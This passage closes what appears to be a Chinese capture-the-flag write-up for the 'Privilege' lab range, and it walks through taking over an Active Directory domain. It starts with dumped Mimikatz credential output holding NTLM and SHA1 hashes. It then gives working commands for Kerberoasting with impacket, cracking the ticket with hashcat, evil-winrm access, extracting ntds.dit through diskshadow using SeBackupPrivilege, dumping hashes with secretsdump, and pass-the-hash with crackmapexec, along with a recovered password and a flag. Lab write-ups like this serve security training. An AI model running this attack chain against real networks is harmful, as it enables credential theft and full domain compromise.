        tspkg :
        wdigest :
         * Username : zhangshuai
         * Domain   : XR-0923
         * Password : (null)
        kerberos :
         * Username : zhangshuai
         * Domain   : XR-0923
         * Password : (null)
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 2064760 (00000000:001f8178)
Session           : Interactive from 2
User Name         : DWM-2
Domain            : Window Manager
Logon Server      : (null)
Logon Time        : 2025/3/3 14:05:16
SID               : S-1-5-90-0-2
        msv :
         [00000003] Primary
         * Username : XR-0923$
         * Domain   : XIAORANG
         * NTLM     : dce5964aedcfef01a9bfab09f4389340
         * SHA1     : 7a3f420e853e8164aaca11636958b900f4a23b8b
        tspkg :
        wdigest :
         * Username : XR-0923$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : XR-0923$
         * Domain   : xiaorang.lab
         * Password : 2f 3c c5 09 4d a2 90 4d 66 ab b8 38 26 61 67 89 68 e0 74 25 fb ea 57 6a c5 ea 10 99 b9 73 30 04 15 03 75 61 80 78 5b 88 c0 1a 44 04 d4 cb 7e b7 22 75 19 e5 1d e6 be 73 4d c7 bc 2b f4 e5 2f ef 33 71 99 f8 0f c3 3c 52 a7 57 cb 7b f8 11 73 bc 88 dc ae da 76 fe 2e 95 be 1f a2 cc 24 8f dd e0 f6 42 55 62 ac d9 3d 5b cc 48 69 29 fe 0e 8b c8 06 68 5b b2 29 38 7e 5c f9 4e 2d 4d 28 63 ce d7 0b a8 9c d4 eb 95 ba 8b c3 45 fc 89 02 2f e6 9f 92 b0 ec e7 9d b0 77 f4 96 31 28 86 34 ff 4b f6 92 a7 5f 4f 3b 24 4c a9 4b 37 fe df f4 4d f0 d0 d2 94 83 7b 99 9f f9 dd 91 9d df 93 84 79 7d b7 46 6b 5d 3f 91 b4 53 e9 e1 d7 b8 d3 95 40 dc 9e 5b a3 57 cd f6 34 ac 29 04 5e 23 e2 5b ca 3b e5 ad 8a fa e7 c2 8c ee 54 0f cd 7d fc c0 a8 7d a2
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 995 (00000000:000003e3)
Session           : Service from 0
User Name         : IUSR
Domain            : NT AUTHORITY
Logon Server      : (null)
Logon Time        : 2025/3/3 13:48:42
SID               : S-1-5-17
        msv :
        tspkg :
        wdigest :
         * Username : (null)
         * Domain   : (null)
         * Password : (null)
        kerberos :
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 997 (00000000:000003e5)
Session           : Service from 0
User Name         : LOCAL SERVICE
Domain            : NT AUTHORITY
Logon Server      : (null)
Logon Time        : 2025/3/3 13:48:40
SID               : S-1-5-19
        msv :
        tspkg :
        wdigest :
         * Username : (null)
         * Domain   : (null)
         * Password : (null)
        kerberos :
         * Username : (null)
         * Domain   : (null)
         * Password : (null)
        ssp :
        credman :
        cloudap :

Authentication Id : 0 ; 999 (00000000:000003e7)
Session           : UndefinedLogonType from 0
User Name         : XR-0923$
Domain            : XIAORANG
Logon Server      : (null)
Logon Time        : 2025/3/3 13:48:39
SID               : S-1-5-18
        msv :
        tspkg :
        wdigest :
         * Username : XR-0923$
         * Domain   : XIAORANG
         * Password : (null)
        kerberos :
         * Username : xr-0923$
         * Domain   : XIAORANG.LAB
         * Password : (null)
        ssp :
        credman :
        cloudap :
```

得到ntlm哈希

```
* Username : XR-0923$
* Domain   : XIAORANG
* NTLM     : dce5964aedcfef01a9bfab09f4389340
* SHA1     : 7a3f420e853e8164aaca11636958b900f4a23b8b
```

向域控查询注册了SPN的用户

```bash
proxychains4 impacket-GetUserSPNs xiaorang.lab/'XR-0923$' -hashes :dce5964aedcfef01a9bfab09f4389340 -dc-ip 172.22.14.11
```

![image-20250303141846922](./images/11.webp)

获取此用户的ST

```bash
proxychains4 impacket-GetUserSPNs xiaorang.lab/'XR-0923$' -hashes :dce5964aedcfef01a9bfab09f4389340 -dc-ip 172.22.14.11 -request-user tianjing
```

![image-20250303142015291](./images/12.webp)

hashcat爆破得到DPQSXSXgh2

继续使用evil-winrm登录

```bash
proxychains evil-winrm -i 172.22.14.11 -u tianjing -p DPQSXSXgh2 2> /dev/null
```

![image-20250303142334537](./images/13.webp)

现在有SeBackupPrivilege权限了。

[谈谈域渗透中常见的可滥用权限及其应用场景（二）-腾讯云开发者社区-腾讯云](https://cloud.tencent.com/developer/article/2215108)

[文章 - 利用卷影拷贝服务提取ntds.dit - 先知社区](https://xz.aliyun.com/news/9123?time__1311=QqGhiIq0xAxUx05x4+22YGC8f=0KG8+AeD&u_atoken=39e457e07f8ef63f83fc942d6cb0e941&u_asig=ac11000117409848976581674e004c)

创建文件raj.dsh

```bash
set context persistent nowriters
add volume c: alias raj
create
expose %raj% z:
```

进行格式转换

```bash
unix2dos raj.dsh
```

先在c盘根目录创建一个文件夹

```bash
mkdir test
```

上传此文件

```bash
upload raj.dsh
```

![image-20250303142808820](./images/14.webp)

卷影拷贝

```
diskshadow /s raj.dsh
```

![image-20250303143151202](./images/15.webp)

生成ntds.dit和system用于接下来的获取哈希

```bash
robocopy /b z:\windows\ntds . ntds.dit
reg save hklm\system system
```

下载文件（这一步可能有一点慢

```bash
download ntds.dit
download system
```

获取哈希

```bash
impacket-secretsdump -ntds ntds.dit -system system local
```

![image-20250303144630126](./images/16.webp)

PTH

```bash
proxychains crackmapexec smb 172.22.14.11 -u administrator -H70c39b547b7d8adec35ad7c09fb1d277 -d xiaorang.lab -x "type Users\Administrator\flag\flag04.txt"
```

![image-20250303143517318](./images/17.webp)

flag04: flag{43ed643b-3166-477b-b700-66a41b920b35}

---

参考文章：

> [【内网渗透】最保姆级的春秋云镜Privilege打靶笔记_云镜内网-CSDN博客](https://blog.csdn.net/uuzeray/article/details/142372470)
>
> [Privilege - 春秋云境 | h0ny’s blog](https://h0ny.github.io/posts/Privilege-%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83/)
>
> [春秋云镜privilege-wp | P4tt0n’s b10g](https://p4tt0n.github.io/2025/03/02/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9Cprivilege-wp/)
